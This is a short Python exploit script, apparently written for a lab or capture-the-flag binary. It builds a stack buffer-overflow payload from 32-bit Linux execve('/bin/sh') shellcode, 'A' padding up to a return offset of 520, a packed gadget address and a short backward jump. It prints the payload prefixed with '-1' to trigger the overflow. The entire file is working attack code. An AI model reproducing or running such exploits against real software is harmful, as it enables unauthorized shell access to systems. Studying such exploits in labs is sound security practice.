#!/usr/bin/python3
import sys
import struct
# old ebp at 516, ret at 520
# \xeb \x80 is negative relative jump



shellcode = (
    b"\xeb\x1f\x5e\x89\x76\x08\x31\xc0"
    + b"\x88\x46\x07\x89\x46\x0c\xb0\x0b"
    + b"\x89\xf3\x8d\x4e\x08\x8d\x56\x0c"
    + b"\xcd\x80\x31\xdb\x89\xd8\x40\xcd"
    + b"\x80\xe8\xdc\xff\xff\xff/bin/sh"
)

gadget = struct.pack('<L', 0x08049262)

buf = b"A" * (520 - len(shellcode))
esp = b"\xeb\x80"


#sys.stdout.buffer.write(b"-1")
sys.stdout.buffer.write(b"-1 " + buf + shellcode + gadget + esp)
